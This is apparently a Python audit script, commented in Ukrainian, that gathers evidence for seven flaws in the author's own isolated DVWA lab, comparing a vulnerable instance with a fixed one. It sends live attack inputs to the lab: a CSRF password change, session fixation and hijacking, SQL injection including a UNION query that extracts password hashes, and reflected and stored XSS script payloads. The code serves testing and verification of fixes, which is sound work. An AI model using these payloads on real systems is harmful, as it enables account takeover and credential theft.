"""Збір доказів експлуатованості F1-F7 на ВЛАСНОМУ ізольованому стенді.

Для кожної вразливості той самий запит надсилається на вразливий (4280) і на
виправлений (4281) стенд; у audit/evidence/<ID>.txt зберігаються запит,
фрагменти реальної відповіді (заголовки, рядки HTML) і висновок, обчислений
з відповіді. Запуск: python audit/collect_evidence.py (стенд має працювати).
"""
import json
import re
import sys
from pathlib import Path

import requests

sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "tests"))
from conftest import (ADMIN_PW, FIXED, VULN, can_login, logged_in, login,  # noqa: E402
                      reset_db, set_cookie_headers, set_level, token)

EV = Path(__file__).resolve().parent / "evidence"
EV.mkdir(exist_ok=True)
STANDS = {"ВРАЗЛИВИЙ стенд 4280": VULN, "ВИПРАВЛЕНИЙ стенд 4281": FIXED}
summary = []


def save(fid, title, cwe, lines, confirmed, fixed_ok):
    text = [f"# {fid}: {title} ({cwe})", ""] + lines + [
        "", f"ВИСНОВОК: вразливість підтверджено на 4280: {confirmed}; "
            f"на 4281 експлойт заблоковано: {fixed_ok}"]
    (EV / f"{fid}.txt").write_text("\n".join(text) + "\n", encoding="utf-8")
    summary.append({"id": fid, "name": title, "cwe": cwe,
                    "confirmed_vulnerable": confirmed, "blocked_on_fixed": fixed_ok})
    print(f"[{fid}] confirmed={confirmed} fixed={fixed_ok}")


def lines_with(html, pattern, n=6):
    return ["    " + l.strip() for l in html.splitlines() if re.search(pattern, l)][:n]


def fresh(base):
    reset_db(base)
    s = login(base)
    assert logged_in(s.login_response), base
    return s


# ---------------------------------------------------------------- F1 CSRF
L, res = [], {}
for name, base in STANDS.items():
    s = fresh(base)
    q = "password_new=hacked16&password_conf=hacked16&Change=Change"
    r = s.get(f"{base}/vulnerabilities/csrf/?{q}")
    changed = can_login(base, "hacked16")
    res[base] = changed
    L += [f"== {name}",
          f"Запит (браузер жертви з чужого сайту, без токена й поточного пароля):",
          f"  GET /vulnerabilities/csrf/?{q}",
          "Фрагмент відповіді:", *lines_with(r.text, r"<pre>|CSRF token"),
          f"Вхід з паролем 'hacked16' після запиту: {'УСПІШНИЙ - пароль змінено' if changed else 'неуспішний - пароль не змінено'}",
          f"Вхід зі старим паролем: {'успішний' if can_login(base, ADMIN_PW) else 'неуспішний'}", ""]
    tv, tf = token(requests.get(f"{VULN}/login.php").text), token(requests.get(f"{FIXED}/login.php").text)
L += ["Анти-CSRF токен (сторінка входу):",
      f"  4280: {tv[:12]}...  довжина {len(tv)} hex = md5(uniqid()) - похідне від часу",
      f"  4281: {tf[:12]}...  довжина {len(tf)} hex = random_bytes(32)"]
save("F1_CSRF", "CSRF: зміна пароля адміністратора", "CWE-352", L, res[VULN], not res[FIXED])

# ------------------------------------------------- F2 слабкі ідентифікатори
L, res = [], {}
for name, base in STANDS.items():
    s = fresh(base)
    vals = []
    for _ in range(5):
        r = s.post(f"{base}/vulnerabilities/weak_id/")
        vals.append(re.search(r"dvwaSession=([^;]+)", r.headers["Set-Cookie"]).group(1))
    seq = all(v.isdigit() for v in vals) and {int(b) - int(a) for a, b in zip(vals, vals[1:])} == {1}
    res[base] = seq
    L += [f"== {name}", "Запит: POST /vulnerabilities/weak_id/  (5 разів, кнопка «Generate»)",
          "Отримані значення dvwaSession:", *[f"    {v}" for v in vals],
          f"Послідовний лічильник (передбачуваний): {seq}", ""]
save("F2_WEAK_SESSION", "Передбачувані ідентифікатори сесії", "CWE-330, CWE-341", L,
     res[VULN], not res[FIXED])

# ------------------------------------------------ F3 атрибути cookie сесії
L, res = [], {}
for name, base in STANDS.items():
    anon = requests.get(f"{base}/login.php").headers.get("Set-Cookie", "")
    s = login(base)
    hdrs = [h for h in set_cookie_headers(s.login_response) if h.startswith("PHPSESSID")]
    wid = s.post(f"{base}/vulnerabilities/weak_id/").headers.get("Set-Cookie", "")
    bad = all("httponly" not in h.lower() and "samesite" not in h.lower() for h in hdrs)
    res[base] = bad
    L += [f"== {name}",
          "Set-Cookie на першому зверненні (GET /login.php, до входу):", f"    {anon}",
          "Set-Cookie у відповіді на вхід (POST /login.php):", *[f"    {h}" for h in hdrs],
          "Set-Cookie модуля Weak Session IDs:", f"    {wid}",
          f"PHPSESSID без HttpOnly і без SameSite: {bad}", ""]
L += ["Примітка: стенд працює по HTTP, тому Secure виправлений код вмикає лише",
      "для HTTPS-запитів (dvwa_is_https); на HTTP-стенді Secure-cookie браузер не",
      "повернув би серверу. Для продуктивного середовища - лише HTTPS (розд. 5)."]
save("F3_COOKIE_FLAGS", "Відсутні атрибути захисту cookie сесії", "CWE-1004, CWE-1275, CWE-614",
     L, res[VULN], not res[FIXED])

# ------------------------------------------------------ F7 фіксація сесії
SID = "rgr16fixationattack0000000000001"
L, res = [], {}
for name, base in STANDS.items():
    reset_db(base)
    victim = requests.Session()
    victim.cookies.set("PHPSESSID", SID, domain=".127.0.0.1", path="/")
    login(base, s=victim)
    after = victim.cookies.get("PHPSESSID", domain=".127.0.0.1")
    att = requests.Session()
    att.cookies.set("PHPSESSID", SID, domain=".127.0.0.1", path="/")
    r = att.get(f"{base}/index.php")
    hijack = logged_in(r)
    res[base] = hijack
    L += [f"== {name}",
          f"1) Зловмисник нав'язує жертві ідентифікатор PHPSESSID={SID}",
          "   (наприклад, через XSS: document.cookie='PHPSESSID=...').",
          "2) Жертва входить як admin. PHPSESSID жертви після входу:", f"    {after}",
          f"   Ідентифікатор змінився: {after != SID}",
          f"3) Зловмисник: GET /index.php з Cookie: PHPSESSID={SID}",
          f"   Підсумковий URL: {r.url}",
          *lines_with(r.text, r"Username:|Logout|Login ::"),
          f"   Зловмисник автентифікований як admin: {hijack}", ""]
save("F7_SESSION_FIXATION", "Фіксація сесії", "CWE-384", L, res[VULN], not res[FIXED])

# ----------------------------------------------------------- F4 SQL-ін'єкція
L, res = [], {}
for name, base in STANDS.items():
    s = fresh(base)
    set_level(s, "low")
    p1 = "1' OR '1'='1"
    r1 = s.get(f"{base}/vulnerabilities/sqli/", params={"id": p1, "Submit": "Submit"})
    p2 = "1' UNION SELECT user, password FROM users -- -"
    r2 = s.get(f"{base}/vulnerabilities/sqli/", params={"id": p2, "Submit": "Submit"})
    hashes = re.findall(r"First name: (\w+)<br />Surname: ([0-9a-f]{32})", r2.text)
    res[base] = len(hashes) > 0
    L += [f"== {name}", f"GET /vulnerabilities/sqli/?id={p1}&Submit=Submit",
          f"  повернено записів: {r1.text.count('First name')}",
          f"GET /vulnerabilities/sqli/?id={p2}&Submit=Submit",
          f"  вилучено пар «користувач : MD5-хеш пароля»: {len(hashes)}",
          *[f"    {u} : {h}" for u, h in hashes],
          *lines_with(r2.text, r"must be a positive integer"), ""]
save("F4_SQLI", "SQL-ін'єкція (UNION, витік хешів паролів)", "CWE-89", L, res[VULN], not res[FIXED])

# ------------------------------------------------------------ F5 відбите XSS
P = "<script>alert('xss16')</script>"
L, res = [], {}
for name, base in STANDS.items():
    s = fresh(base)
    r = s.get(f"{base}/vulnerabilities/xss_r/", params={"name": P})
    res[base] = P in r.text
    L += [f"== {name}", f"GET /vulnerabilities/xss_r/?name={P}", "Фрагмент відповіді:",
          *lines_with(r.text, r"Hello"), f"Навантаження у відповіді без екранування: {P in r.text}", ""]
save("F5_XSS_R", "Відбите XSS", "CWE-79", L, res[VULN], not res[FIXED])

# ---------------------------------------------------------- F6 збережене XSS
P = "<script>alert('stored16')</script>"
L, res = [], {}
for name, base in STANDS.items():
    s = fresh(base)
    s.post(f"{base}/vulnerabilities/xss_s/",
           data={"txtName": "rgr16", "mtxMessage": P, "btnSign": "Sign Guestbook"})
    r = s.get(f"{base}/vulnerabilities/xss_s/")
    res[base] = P in r.text
    L += [f"== {name}", f"POST /vulnerabilities/xss_s/  txtName=rgr16&mtxMessage={P}&btnSign=Sign+Guestbook",
          "Повторний GET /vulnerabilities/xss_s/ - фрагмент:", *lines_with(r.text, r"rgr16"),
          f"Збережений скрипт виводиться без екранування: {P in r.text}", ""]
save("F6_XSS_S", "Збережене XSS у гостьовій книзі", "CWE-79", L, res[VULN], not res[FIXED])

for b in (VULN, FIXED):
    reset_db(b)
(EV / "summary.json").write_text(json.dumps(summary, ensure_ascii=False, indent=2), encoding="utf-8")
